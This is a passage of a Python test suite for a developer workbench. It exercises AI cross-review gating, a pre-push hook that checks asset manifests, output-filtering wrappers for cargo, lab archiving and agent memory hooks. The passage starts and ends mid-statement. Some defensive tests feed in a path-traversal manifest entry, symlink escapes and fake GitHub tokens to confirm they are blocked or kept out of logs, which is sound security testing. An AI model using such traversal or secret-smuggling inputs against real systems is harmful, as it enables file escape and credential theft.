  try:return repo_wbconf.has_authorizing_code_review(str(primary),tree_oid,ttl_minutes=45.0)
  finally:
   if old_state is None:os.environ.pop("FACTORIO_WB_STATE",None)
   else:os.environ["FACTORIO_WB_STATE"]=old_state
 _run_ok([cr,"--kind","visual","--goal","v","--image",str(cand_png),"--repo",str(wt_dir)],base_env,capture_output=True);assert not _check_auth();_run_ok([cr,"--kind","plan","--goal","p","--repo",str(wt_dir),"--diff","main...HEAD"],base_env,capture_output=True);assert not _check_auth();_run_ok([cr,"--kind","code","--goal","partial","--repo",str(wt_dir),"--file",str(wt_dir/"src.rs")],base_env,capture_output=True);assert not _check_auth();(wt_dir/"src.rs").write_text("fn main() { /* dirty */ }\n");_run_ok([cr,"--kind","code","--goal","dirty wt","--repo",str(wt_dir),"--diff","main...HEAD"],base_env,capture_output=True);_g("git",str(wt_dir),env,"checkout","--","src.rs");assert not _check_auth();_run_ok([cr,"--kind","code","--goal","r1 issues","--repo",str(wt_dir),"--diff","main...HEAD"],dict(base_env,W1_CODEX_MODE="issues_major"),capture_output=True);assert not _check_auth();notes_f=tp/"r1-notes.md";notes_f.write_text("Rejected minor item with evidence.\n");_run_ok([cr,"--kind","code","--goal","r2 blocker","--repo",str(wt_dir),"--diff","main...HEAD","--round","2","--notes",str(notes_f)],dict(base_env,W1_CODEX_MODE="issues_blocker"),capture_output=True);assert not _check_auth();_run_ok([cr,"--kind","code","--goal","r2 without fresh r1","--repo",str(wt_dir),"--diff","main...HEAD","--round","2","--notes",str(notes_f)],dict(base_env,W1_CODEX_MODE="issues_major",W1_OPUS_MODE="ok"),capture_output=True);assert not _check_auth();_run_ok([cr,"--kind","code","--goal","r1 fresh","--repo",str(wt_dir),"--diff","main...HEAD"],dict(base_env,W1_CODEX_MODE="issues_major"),capture_output=True);_run_ok([cr,"--kind","code","--goal","same fam","--repo",str(wt_dir),"--diff","main...HEAD","--author-family","gemini","--reviewer","antigravity"],base_env,capture_output=True);assert not _check_auth();_run_ok([cr,"--kind","code","--goal","r2 adjudicated","--repo",str(wt_dir),"--diff","main...HEAD","--round","2","--notes",str(notes_f)],dict(base_env,W1_CODEX_MODE="issues_major",W1_OPUS_MODE="ok"),capture_output=True);_g("git",str(primary),env,"merge","--ff-only","-q","feat/a");assert _check_auth()is True
 if agy_log.exists():agy_log.unlink()
 r_q1=_run_t([cr,"--kind","doc","--goal","trigger opus 95h cap","--file",str(notes_f)],dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"));assert r_q1.returncode==0;state_root=tp/".local/share/factorio-workbench/state";cd_file=state_root/"quota-cooldowns.json";cd_lock=state_root/"quota-cooldowns.json.lock";assert cd_file.is_file()and cd_lock.is_file();cd_doc=json.loads(cd_file.read_text());pools=cd_doc.get("pools",cd_doc);assert "agy:claude_gpt" in pools;exp_95h=float(pools["agy:claude_gpt"]["expires_at"]);assert(95*3600)<(exp_95h-time.time())<=(96*3600);agy_log.unlink();r_q2=_run_t([cr,"--kind","doc","--goal","cached skip opus","--file",str(notes_f)],dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"));assert r_q2.returncode==0;assert not agy_log.exists();r_q3=_run_t([cr,"--kind","doc","--goal","codex author uses agy gemini","--file",str(notes_f)],dict(base_env,CODEX_THREAD_ID="t-cdx",W1_GEMINI_MODE="ok",W1_OPUS_MODE="quota_95h"));assert r_q3.returncode==0;agy_calls=[json.loads(ln)for ln in agy_log.read_text().splitlines()if ln.strip()];assert len(agy_calls)==1 and "gemini" in agy_calls[0]["model"];r_q4=_run_t([cr,"--kind","doc","--goal","codex clock cap","--file",str(notes_f),"--reviewer","codex"],dict(base_env,W1_CODEX_MODE="quota_clock"));assert r_q4.returncode==4;pools2=json.loads(cd_file.read_text()).get("pools",{});assert "codex:chatgpt" in pools2;assert 60<(float(pools2["codex:chatgpt"]["expires_at"])-time.time())<=905;r_st=_run_t([wbs],base_env);assert r_st.returncode==0;assert "agy:claude_gpt" in r_st.stdout and "codex:chatgpt" in r_st.stdout;r_probe=_run_t([cr,"--probe-quota","--kind","doc","--goal","clear pools","--file",str(notes_f)],dict(base_env,W1_CODEX_MODE="ok",W1_OPUS_MODE="ok"));assert r_probe.returncode==0;pools_cleared=json.loads(cd_file.read_text()).get("pools",{});assert "agy:claude_gpt" not in pools_cleared and "codex:chatgpt" not in pools_cleared
def test_w2_pre_push_hook_chaining_review_gate_and_committed_tree_manifests(tmp_path:Path):
 tp=tmp_path;import hashlib;env=_env(tp);_inst_ok(env);cr=_lbin(tp,"cross-review");pre_push_bin=_lbin(tp,"wb-git-pre-push");verify_bin=_lbin(tp,"wb-verify");assert Path(pre_push_bin).is_file();assert Path(verify_bin).is_file();_stub(tp/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n",);_stub(tp/".local/bin"/"agy",AGY_STUB)
 def _init_repo_pair(name:str,custom_hooks_dir:Path|None=None):
  bare=tp/f"{name}-origin.git";repo=tp/"code"/name;repo.mkdir(parents=True);_run_ok(["git","init","-q","--bare","-b","main",str(bare)],env);_g("git",str(repo),env,"init","-q","-b","main");_g("git",str(repo),env,"config","user.email","t@e.c");_g("git",str(repo),env,"config","user.name","T");_g("git",str(repo),env,"remote","add","origin",str(bare))
  if custom_hooks_dir is not None:custom_hooks_dir.mkdir(parents=True,exist_ok=True);_g("git",str(repo),env,"config","core.hooksPath",str(custom_hooks_dir))
  (repo/"lib.rs").write_text("pub fn v() -> u32 { 1 }\n");_g("git",str(repo),env,"add",".");_g("git",str(repo),env,"commit","-q","-m","seed");_g("git",str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","-u","origin","main");return repo,bare
 custom_hooks=tp/"custom-git-hooks";repo,_bare=_init_repo_pair("litho",custom_hooks_dir=custom_hooks);chain_log=tp/"chained-hook.json";_stub(custom_hooks/"pre-push",NL.join(["#!/usr/bin/env python3","import json, os, sys","stdin_data = sys.stdin.read()","log = os.environ.get('CHAIN_LOG')","if log:","    open(log, 'w', encoding='utf-8').write(json.dumps({'argv': sys.argv[1:], 'stdin': stdin_data}))","sys.exit(int(os.environ.get('CHAIN_EXIT', '0')))","",]),)
 for _ in range(2):ri=_run_t([pre_push_bin,"install","--repo",str(repo)],env);assert ri.returncode==0
 wt=tp/"orca-wt"/"r33-ramp";wt.parent.mkdir(parents=True,exist_ok=True);_g("git",str(repo),env,"worktree","add","-q","-b","topic/ramp",str(wt),"main");(wt/"lib.rs").write_text("pub fn v() -> u32 { 2 }\n");_g("git",str(wt),env,"add","lib.rs");_g("git",str(wt),env,"commit","-q","-m","bump v");p_unrev=_run_t(["git","-C",str(wt),"push","origin","topic/ramp:main"],dict(env,CHAIN_LOG=str(chain_log)));assert p_unrev.returncode!=0;assert "cross-review" in(p_unrev.stderr+p_unrev.stdout);p_feat=_run_t(["git","-C",str(wt),"push","origin","topic/ramp:refs/heads/topic/ramp"],dict(env,CHAIN_LOG=str(chain_log)));assert p_feat.returncode==0;chained_payload=json.loads(chain_log.read_text());assert chained_payload["argv"][0]=="origin";assert "refs/heads/topic/ramp" in chained_payload["stdin"];p_chain_fail=_run_t(["git","-C",str(wt),"push","origin",":refs/heads/topic/ramp"],dict(env,CHAIN_LOG=str(chain_log),CHAIN_EXIT="7"));assert p_chain_fail.returncode!=0;rcr=_run_t([cr,"--kind","code","--goal","bump v","--repo",str(wt),"--diff","main...HEAD"],env);assert rcr.returncode==0;_g("git",str(repo),env,"merge","--ff-only","-q","topic/ramp");chain_log.unlink(missing_ok=True);p_ff=_run_t(["git","-C",str(repo),"push","origin","topic/ramp:refs/heads/topic/ramp-v2","main:refs/heads/main"],dict(env,CHAIN_LOG=str(chain_log)));assert p_ff.returncode==0;chained_multi=json.loads(chain_log.read_text());assert len([ln for ln in chained_multi["stdin"].splitlines()if ln.strip()])==2;vault=tp/"vault";vbare=tp/"vault-origin.git";_run_ok(["git","init","-q","--bare","-b","main",str(vbare)],env);_g("git",str(vault),env,"init","-q","-b","main");_g("git",str(vault),env,"config","user.email","t@e.c");_g("git",str(vault),env,"config","user.name","T");_g("git",str(vault),env,"remote","add","origin",str(vbare));(vault/"Notes.md").write_text("# Clean vault note\n");_g("git",str(vault),env,"add","-A");_g("git",str(vault),env,"commit","-q","-m","vault note");pv=_run_t(["git","-C",str(vault),"push","origin","main"],env);assert pv.returncode==0;(vault/"SHA256SUMS.pinned").write_text("a"*64+"  missing_in_vault.bin\n");_g("git",str(vault),env,"add","SHA256SUMS.pinned");_g("git",str(vault),env,"commit","-q","-m","broken vault manifest");assert _run_t(["git","-C",str(vault),"push","origin","main"],env).returncode!=0;repo2,_bare2=_init_repo_pair("assets-game");(repo2/".gitignore").write_text("/assets/glb/*.glb\n");(repo2/"assets"/"glb").mkdir(parents=True);glb_bytes=b"glTF\x02\x00\x00\x00\x0c\x00\x00\x00";glb_hash=hashlib.sha256(glb_bytes).hexdigest();ignored_glb=repo2/"assets"/"glb"/"r29_step_ramp_belt.glb";ignored_glb.write_bytes(glb_bytes);(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  glb/r29_step_ramp_belt.glb\n");_g("git",str(repo2),env,"add",".gitignore","assets/SHA256SUMS.pinned");_g("git",str(repo2),env,"commit","-q","-m","add sums without glb");p_ign=_run_t(["git","-C",str(repo2),"push","origin","main"],dict(env,REVIEW_SKIP="hotfix"))
 assert p_ign.returncode!=0;assert "r29_step_ramp_belt.glb" in(p_ign.stderr+p_ign.stdout);_g("git",str(repo2),env,"add","-f","assets/glb/r29_step_ramp_belt.glb");p_staged=_run_t(["git","-C",str(repo2),"push","origin","main"],dict(env,REVIEW_SKIP="hotfix"));assert p_staged.returncode!=0;_g("git",str(repo2),env,"reset","-q","HEAD","assets/glb/r29_step_ramp_belt.glb");ext_glb=tp/"external.glb";ext_glb.write_bytes(glb_bytes);ignored_glb.unlink();ignored_glb.symlink_to(ext_glb);_g("git",str(repo2),env,"add","-f","assets/glb/r29_step_ramp_belt.glb");_g("git",str(repo2),env,"commit","-q","-m","commit symlink glb");p_sym=_run_t(["git","-C",str(repo2),"push","origin","main"],dict(env,REVIEW_SKIP="hotfix"));assert p_sym.returncode!=0 and "symlink" in(p_sym.stderr+p_sym.stdout).lower();sub_repo=tp/"sub-glb";sub_repo.mkdir();_g("git",str(sub_repo),env,"init","-q","-b","main");_g("git",str(sub_repo),env,"config","user.email","t@e.c");_g("git",str(sub_repo),env,"config","user.name","T");(sub_repo/"x").write_text("x");_g("git",str(sub_repo),env,"add","x");_g("git",str(sub_repo),env,"commit","-q","-m","sub");sub_oid=subprocess.run(["git","-C",str(sub_repo),"rev-parse","HEAD"],capture_output=True,text=True,check=True).stdout.strip();ignored_glb.unlink();ignored_glb.write_bytes(glb_bytes);_g("git",str(repo2),env,"rm","-q","--cached","assets/glb/r29_step_ramp_belt.glb");_g("git",str(repo2),env,"add","-f","assets/glb/r29_step_ramp_belt.glb");_g("git",str(repo2),env,"update-index","--add","--cacheinfo",f"160000,{sub_oid},assets/glb/gitlink_mod.glb");(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"glb/gitlink_mod.glb"}]}));_g("git",str(repo2),env,"add","assets/r33_glb_manifest.json");_g("git",str(repo2),env,"commit","-q","-m","add gitlink manifest");p_gitlink=_run_t(["git","-C",str(repo2),"push","origin","main"],dict(env,REVIEW_SKIP="hotfix"))
 assert p_gitlink.returncode!=0 and "gitlink" in(p_gitlink.stderr+p_gitlink.stdout).lower();_g("git",str(repo2),env,"update-index","--force-remove","assets/glb/gitlink_mod.glb");(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  ../lib.rs\n");(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"files":["glb/r29_step_ramp_belt.glb"]}));_g("git",str(repo2),env,"add","assets/SHA256SUMS.pinned","assets/r33_glb_manifest.json");_g("git",str(repo2),env,"commit","-q","-m","traversal sums");p_trav=_run_t(["git","-C",str(repo2),"push","origin","main"],dict(env,REVIEW_SKIP="hotfix"));assert p_trav.returncode!=0;spaced_glb=repo2/"assets"/"glb"/"step ramp belt v2.glb";spaced_glb.write_bytes(glb_bytes);(repo2/"assets"/"SHA256SUMS.pinned").write_text(f"{glb_hash}  glb/r29_step_ramp_belt.glb\n{glb_hash} *glb/step ramp belt v2.glb\n",);(repo2/"assets"/"r33_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"glb/r29_step_ramp_belt.glb"},{"path":"glb/step ramp belt v2.glb"}]}),);_g("git",str(repo2),env,"add","-f","assets/glb/step ramp belt v2.glb","assets/SHA256SUMS.pinned","assets/r33_glb_manifest.json");_g("git",str(repo2),env,"commit","-q","-m","commit regular glbs");rv=_run_t([verify_bin,"--repo",str(repo2)],env);assert rv.returncode==0;p_ok=_run_t(["git","-C",str(repo2),"push","origin","HEAD:main"],dict(env,REVIEW_SKIP="verified asset commit"));assert p_ok.returncode==0
def test_w3_wb_run_cargo_clippy_and_verified_bevy_adapters(tmp_path:Path):
 c=tmp_path;import time;a=_env(c);i=c/"wb-logs";a["WB_LOG_DIR"]=str(i);_inst_ok(a);b=_lbin(c,"wb-run");m=str(c/".local/share/factorio-workbench/hooks"/"helper-hint.sh");assert Path(b).is_file();u=NL.join(["#!/usr/bin/env python3","import os, sys","sub = sys.argv[1] if len(sys.argv) > 1 else ''","mode = os.environ.get('W3_CARGO_MODE', 'fail_one')","for i in range(120):","    print(f'   Compiling crate_{i} v0.1.0')","if sub == 'clippy':","    print('warning: needless borrow\\n  --> crates/sim/src/lib.rs:42:9\\n   |\\n42 |     foo(&x);\\n   |         ^^')","    sys.exit(0)","for i in range(80):","    print(f'test sim::case_{i} ... ok')","if mode == 'green':","    print('\\ntest result: ok. 80 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.12s\\n')","    sys.exit(0)","print('test sim::panics ... FAILED')","print('\\nfailures:\\n\\n---- sim::panics stdout ----')","print(\"thread 'sim::panics' panicked at crates/sim/src/lib.rs:99:5:\\nassertion `left == right` failed: 7 != 8\")","print('\\nfailures:\\n    sim::panics\\n')","print('test result: FAILED. 80 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.15s')","sys.exit(101)","",])
 _stub(c/".local/bin"/"cargo",u);f=_run_t([b,"cargo-test","--workspace"],a);assert f.returncode==101;assert "Compiling crate_10" not in f.stdout;assert "test sim::case_10 ... ok" not in f.stdout;assert "assertion `left == right` failed: 7 != 8" in f.stdout;assert "test result: FAILED. 80 passed; 1 failed" in f.stdout;n=list(i.glob("*.log"));assert len(n)>=1 and "Compiling crate_50" in n[0].read_text();j=_run_t([b,"cargo-test","--workspace"],dict(a,W3_CARGO_MODE="green"));assert j.returncode==0;assert "Compiling crate_" not in j.stdout;assert "80 passed" in j.stdout;g=_run_t([b,"clippy","--workspace"],a);assert g.returncode==0;assert "needless borrow" in g.stdout and "crates/sim/src/lib.rs:42:9" in g.stdout;assert "Compiling crate_" not in g.stdout;o=c/"sleeper.py";pid_rec=c/"grandchild.pid";_stub(o,NL.join(["#!/usr/bin/env python3","import subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import time; time.sleep(30)'])",f"open({str(pid_rec)!r}, 'w').write(str(p.pid))","sys.stdout.flush()","time.sleep(30)","",]),);v=_run_t([b,"bevy-lavapipe","--timeout","1","--",str(o)],a);assert v.returncode==124;time.sleep(0.2);gpid=int(pid_rec.read_text().strip())
 try:
  os.kill(gpid,0);p=Path(f"/proc/{gpid}/stat")
  if not(p.exists()and ") Z " in p.read_text(encoding="utf-8",errors="replace")):raise AssertionError(f"grandchild {gpid} leaked after wb-run timeout")
 except ProcessLookupError:pass
 d=c/"fake-bevy";env_dump=c/"bevy-env.json";_stub(d,NL.join(["#!/usr/bin/env python3","import json, os, sys","ALLOW = ('LP_NUM_THREADS', 'RUST_LOG', 'VK_ICD_FILENAMES', 'VK_DRIVER_FILES', 'LIBGL_ALWAYS_SOFTWARE', 'MESA_LOADER_DRIVER_OVERRIDE', 'WGPU_ADAPTER_NAME', 'WGPU_BACKEND', 'WGPU_POWER_PREFERENCE')","doc = {k: os.environ[k] for k in ALLOW if k in os.environ}","doc['has_synthetic_ci_secret'] = ('SYNTHETIC_CI_SECRET' in os.environ)",f"open({str(env_dump)!r}, 'w').write(json.dumps(doc))","mode = os.environ.get('W3_BEVY_ADAPTER', 'lavapipe')","if mode == 'lavapipe':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa 24.2\", backend: Vulkan }')","    print('SMOKE_READY 60/60 pipelines')","elif mode == 'hw_nvidia':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"NVIDIA RTX 2000 Ada Generation Laptop GPU\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595.112.07\", backend: Vulkan }')","    print('FRAME_P95_MS=3.42')","elif mode == 'multi_enum_fallback':","    print('DEBUG wgpu_hal::vulkan: Enumerated candidate AdapterInfo { name: \"NVIDIA RTX 2000 Ada\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595\", backend: Vulkan }')","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa\", backend: Vulkan }')","elif mode == 'silent':","    print('App exited without logging any adapter')","sys.exit(0)","",]),)
 e=dict(a,VK_ICD_FILENAMES="/poison/icd.json",VK_DRIVER_FILES="/poison/driver.json",LIBGL_ALWAYS_SOFTWARE="1",MESA_LOADER_DRIVER_OVERRIDE="zink",LP_NUM_THREADS="2",SYNTHETIC_CI_SECRET="ghp_synthetic_never_serialize_to_tmp_99",);w=_run_t([b,"cargo-test","--workspace"],dict(e,W3_CARGO_MODE="green"));assert w.returncode==0;q=_run_t([b,"bevy-lavapipe","--",str(d)],dict(e,W3_BEVY_ADAPTER="lavapipe"));assert q.returncode==0;assert "[CPU-LAVAPIPE: VERIFIED - functional/CI only, invalid for GPU ms budgets]" in q.stdout;x=env_dump.read_text();h=json.loads(x);assert h["has_synthetic_ci_secret"]is True
 y=str(len(os.sched_getaffinity(0))if hasattr(os,"sched_getaffinity")else(os.cpu_count()or 1));assert h["LP_NUM_THREADS"]==y;assert "MESA_LOADER_DRIVER_OVERRIDE" not in h;assert "/poison/icd.json" not in h.get("VK_ICD_FILENAMES","");z=_run_t([b,"bevy-lavapipe","--",str(d)],dict(e,W3_BEVY_ADAPTER="hw_nvidia"));assert z.returncode==2;s=_run_t([b,"bevy-vulkan","--",str(d)],dict(e,W3_BEVY_ADAPTER="hw_nvidia"));assert s.returncode==0;assert "[HW-VULKAN: VERIFIED NVIDIA RTX 2000 Ada Generation Laptop GPU]" in s.stdout;_l=json.loads(env_dump.read_text())
 for _p in("VK_ICD_FILENAMES","VK_DRIVER_FILES","LIBGL_ALWAYS_SOFTWARE","MESA_LOADER_DRIVER_OVERRIDE"):assert _p not in _l
 for _y in list(i.glob("*.log")):t=_y.read_text();assert "SYNTHETIC_CI_SECRET" not in t and "ghp_synthetic_never_serialize" not in t
 k=_run_t([b,"bevy-vulkan","--",str(d)],dict(e,W3_BEVY_ADAPTER="multi_enum_fallback"));assert k.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(k.stdout+k.stderr);l=_run_t([b,"bevy-vulkan","--",str(d)],dict(e,W3_BEVY_ADAPTER="silent"));assert l.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(l.stdout+l.stderr);_z=_run_t([m],a,input=json.dumps({"session_id":"w3-h1","tool_name":"Bash","tool_input":{"command":"cargo test --workspace"}}));assert "wb-run" in json.loads(_z.stdout)["hookSpecificOutput"]["additionalContext"];_q=_run_t([m],a,input=json.dumps({"session_id":"w3-h2","tool_name":"Bash","tool_input":{"command":"wb-run cargo-test --workspace"}}));assert _q.stdout==""
def test_w4_orca_path_guard_wb_rm_worktree_and_wb_archive_lab(tmp_path):
 c=tmp_path;import hashlib;env=_env(c);_inst_ok(env);g=_lbin(c,'wb-rm-worktree');f=_lbin(c,'wb-archive-lab');l=_lbin(c,'wt');y=_lbin(c,'wb-status');z=str(c/'.local/share/factorio-workbench/hooks'/'helper-hint.sh');assert Path(g).is_file();assert Path(f).is_file();early_bin=c/'early-bin';late_bin=c/'late-bin';early_bin.mkdir();late_bin.mkdir();_stub(early_bin/'orca',"#!/bin/sh\necho 'GNOME Orca screen reader 46.0'\n");_stub(late_bin/'orca-ide','#!/bin/sh\nif [ "$1" = --help ]; then echo \'orca worktree agent-context\'; elif [ "$1" = --version ]; then echo \'1.4.312\'; else echo \'{"ok":true,"result":{"worktrees":[]}}\'; fi\n');m=dict(env,PATH=f"{early_bin}:{late_bin}:{env['PATH']}");n=_run_t([str(REPO/'install.sh'),'check'],m);assert '[WARN] orca' in n.stdout and 'screen reader' in n.stdout.lower();o=_run_t([y],m);assert 'screen reader' in o.stdout.lower()or 'orca:WARN' in o.stdout;ar=_run_t([z],env,input=json.dumps({'session_id':'w4-h1','tool_name':'Bash','tool_input':{'command':'orca worktree rm --worktree id:abc --delete-branch'}}));assert 'wb-rm-worktree' in json.loads(ar.stdout)['hookSpecificOutput']['additionalContext'];d=c/'code'/'skyfoundry';d.mkdir(parents=True);_g('git',str(d),env,'init','-q','-b','main');_g('git',str(d),env,'config','user.email','t@e.c');_g('git',str(d),env,'config','user.name','T');(d/'.gitignore').write_text('/dist/\n/release/\n');(d/'main.rs').write_text('fn main() {}\n');_g('git',str(d),env,'add','.');_g('git',str(d),env,'commit','-q','-m','init');am=_run_ok([l,'create',str(d),'pkg-build'],env,capture_output=True,text=True);e=Path(am.stdout.strip());assert e.is_dir();h=b'LINUX64_RELEASE_TAR_GZ_PAYLOAD_V1';ab=hashlib.sha256(h).hexdigest();(e/'dist').mkdir();(e/'dist'/'Skyfoundry-linux64.tar.gz').write_bytes(h);j=_run_t([g,'pkg-build','--delete-branch'],env);assert j.returncode!=0;assert 'Skyfoundry-linux64.tar.gz' in j.stderr+j.stdout;assert e.is_dir();_t=e/'backup';at=_run_t([g,'pkg-build','--preserve-dist',str(_t)],env);assert at.returncode!=0 and e.is_dir();p=c/'sym-into-wt';p.symlink_to(e);_y=_run_t([g,'pkg-build','--preserve-dist',str(p/'saved')],env);assert _y.returncode!=0 and e.is_dir();i=c/'preserve-conflict';(i/'dist').mkdir(parents=True);(i/'dist'/'Skyfoundry-linux64.tar.gz').write_bytes(b'OLDER_DIFFERENT_BUILD');af=_run_t([g,'pkg-build','--preserve-dist',str(i)],env);assert af.returncode!=0 and e.is_dir();assert(i/'dist'/'Skyfoundry-linux64.tar.gz').read_bytes()==b'OLDER_DIFFERENT_BUILD';(d/'dist').mkdir();(d/'dist'/'Skyfoundry-linux64.tar.gz').write_bytes(b'STALE_PRIMARY_DIST');ag=_run_t([g,'pkg-build'],env);assert ag.returncode!=0 and e.is_dir();q=c/'preserved-artifacts';ah=_run_t([g,'pkg-build','--preserve-dist',str(q),'--delete-branch'],env);assert ah.returncode==0;assert not e.exists();r=q/'dist'/'Skyfoundry-linux64.tar.gz';assert r.is_file()and hashlib.sha256(r.read_bytes()).hexdigest()==ab;ai=_run_ok([l,'create',str(d),'pkg-same'],env,capture_output=True,text=True);k=Path(ai.stdout.strip());(d/'dist'/'Skyfoundry-linux64.tar.gz').write_bytes(h);(k/'dist').mkdir();(k/'dist'/'Skyfoundry-linux64.tar.gz').write_bytes(h);aj=_run_t([g,'pkg-same','--delete-branch'],env);assert aj.returncode==0;assert not k.exists();a=c/'ashbreak-lab';a.mkdir();(a/'ProductionSpec.md').write_text('# Spec\nLuma 19/75/167\n');(a/'boards').mkdir();(a/'boards'/'07-crossing.png').write_bytes(b'\x89PNG\r\n\x1a\nboard07');(a/'target'/'debug').mkdir(parents=True);(a/'target'/'debug'/'huge.rlib').write_bytes(b'X'*4096);(a/'.venv'/'bin').mkdir(parents=True);(a/'.venv'/'bin'/'python').write_text('venv');(a/'__pycache__').mkdir();(a/'__pycache__'/'x.pyc').write_bytes(b'pyc');(a/'raw.exr').write_bytes(b'EXR_FLOAT_BUFFER');(a/'depth.npy').write_bytes(b'NUMPY_ARRAY');(a/'scene.blend1').write_bytes(b'BLEND_BACKUP');(a/'scratch.tmp').write_bytes(b'TMP');_r=c/'vault/Plans';s=c/'outside-vault'
 b=_r/'2026-12-26-ashbreak-lab';an=_run_t([f,str(a),str(s)],env);assert an.returncode!=0 and(not s.exists());t=a/'.env';t.write_text('FOO=bar\n');ao=_run_t([f,str(a),str(b)],env);assert ao.returncode!=0 and(not b.exists());t.unlink();u=a/'boards'/'escape.png';u.symlink_to(a/'ProductionSpec.md');_w=_run_t([f,str(a),str(b)],env);assert _w.returncode!=0 and(not b.exists());u.unlink();v=a/'pipe.fifo';os.mkfifo(v);ak=_run_t([f,str(a),str(b)],env);assert ak.returncode!=0 and(not b.exists());v.unlink();w=a/'lab_config.json';w.write_text(json.dumps({'token':'ghp_'+'Z'*30}));ap=_run_t([f,str(a),str(b)],env);assert ap.returncode==3 and(not b.exists());w.unlink();aq=_run_t([f,str(a),str(b),'--dry-run'],env);assert aq.returncode==0 and(not b.exists());al=_run_t([f,str(a),str(b)],env);assert al.returncode==0;assert(b/'ProductionSpec.md').is_file();assert(b/'boards'/'07-crossing.png').is_file();assert not(b/'target').exists();assert not(b/'.venv').exists();assert not(b/'raw.exr').exists();assert not(b/'depth.npy').exists();x=json.loads((b/'ARCHIVE_MANIFEST.json').read_text());assert 'ProductionSpec.md' in x['files'];assert 'boards/07-crossing.png' in x['files'];ac=_run_t([f,str(a),str(b)],env);assert ac.returncode!=0;(a/'Measurements.md').write_text('Mean error 2.01/255\n');au=_run_t([f,str(a),str(b),'--overwrite'],env);assert au.returncode==0;assert(b/'Measurements.md').is_file()
def test_w5_canonical_project_scoped_memory_import_and_dual_harness_hooks(tmp_path:Path):
 tp=tmp_path;import datetime;import statistics;import time;env=_env(tp);iso_codex=tp/".codex";env["CODEX_HOME"]=str(iso_codex);_inst_ok(env);wbmem_bin=_lbin(tp,"wb-memory");wbs_bin=_lbin(tp,"wb-status");stale_bin=_lbin(tp,"memory-stale");hook_py=str(tp/".local/share/factorio-workbench/hooks"/"memory-inject.py");assert Path(wbmem_bin).is_file();canonical_mem=tp/".local/share/factorio-workbench/memory";r_st0=_run_t([wbs_bin],env);assert r_st0.returncode==0;assert ".claude" not in r_st0.stdout;assert str(canonical_mem)in r_st0.stdout or "memory" in r_st0.stdout;agy_hooks=json.loads((tp/".gemini/config"/"hooks.json").read_text());assert agy_hooks["factorio-workbench-memory-prompt"]["PreInvocation"][0]["command"].endswith("memory-inject.py");assert agy_hooks["factorio-workbench-memory-shell"]["PreToolUse"][0]["matcher"]=="run_command";cdx_hooks=json.loads((iso_codex/"hooks.json").read_text());assert any("WB_HOOK_ADAPTER=codex" in h["command"]and h["command"].endswith("memory-inject.py")for g in cdx_hooks["hooks"]["UserPromptSubmit"]for h in g["hooks"]);assert any(g.get("matcher")=="Bash" and any("memory-inject.py" in h["command"]for h in g["hooks"])for g in cdx_hooks["hooks"]["PreToolUse"]);repo_a=tp/"code"/"skyfoundry";repo_b=tp/"code"/"factorio-mod";unrecognized_dir=tp/"unrecognized-scratch";unrecognized_dir.mkdir(parents=True)
 for rp in(repo_a,repo_b):rp.mkdir(parents=True);_g("git",str(rp),env,"init","-q","-b","main");_g("git",str(rp),env,"config","user.email","t@e.c");_g("git",str(rp),env,"config","user.name","T");(rp/"README.md").write_text("# p\n");_g("git",str(rp),env,"add",".");_g("git",str(rp),env,"commit","-q","-m","init")
 wt_a=tp/"orca-wt"/"skyfoundry-slice";wt_a.parent.mkdir(parents=True);_g("git",str(repo_a),env,"worktree","add","-q","-b","feat/slice",str(wt_a),"main");r_bad_add=_run_t([wbmem_bin,"add","Orphan note","--tags","shader,pipeline"],env,cwd=str(unrecognized_dir));assert r_bad_add.returncode!=0;r_add_a=_run_t([wbmem_bin,"add","Skyfoundry shader pipeline rule","--tags","shader,pipeline,ash","--triggers",r"cargo\s+run.*--smoke","--body","SKYFOUNDRY_SECRET_RULE_ALPHA: clamp pre-AgX match.wgsl luma."],env,cwd=str(repo_a));assert r_add_a.returncode==0;r_add_b=_run_t([wbmem_bin,"add","Factorio shader pipeline rule","--tags","shader,pipeline,ash","--triggers",r"factorio-run\s+blender","--body","FACTORIO_SECRET_RULE_BETA: use 45-deg ortho sprite bounces."],env,cwd=str(repo_b));assert r_add_b.returncode==0;r_add_g=_run_t([wbmem_bin,"add","Global Linux shader pipeline rule","--tags","shader,pipeline","--global","--body","GLOBAL_RULE_GAMMA: never commit API keys."],env,cwd=str(unrecognized_dir));assert r_add_g.returncode==0;assert not list((tp/"vault").rglob("*.sqlite"));r_stale=_run_t([stale_bin],env);assert r_stale.returncode==0 and "unlinked memory file" not in r_stale.stdout;agy_env=dict(env,WB_HOOK_ADAPTER="antigravity");agy_prompt_in=json.dumps({"hookEventName":"PreInvocation","conversationId":"agy-conv-1","cwd":str(wt_a),"lastUserInput":"tune shader pipeline ash luma in engine",});r_agy_p=_run_t([hook_py],agy_env,input=agy_prompt_in);assert r_agy_p.returncode==0 and r_agy_p.stdout.strip();agy_p_doc=json.loads(r_agy_p.stdout);agy_msg=agy_p_doc["injectSteps"][0]["systemMessage"]["systemMessage"];assert "SKYFOUNDRY_SECRET_RULE_ALPHA" in agy_msg;assert "GLOBAL_RULE_GAMMA" in 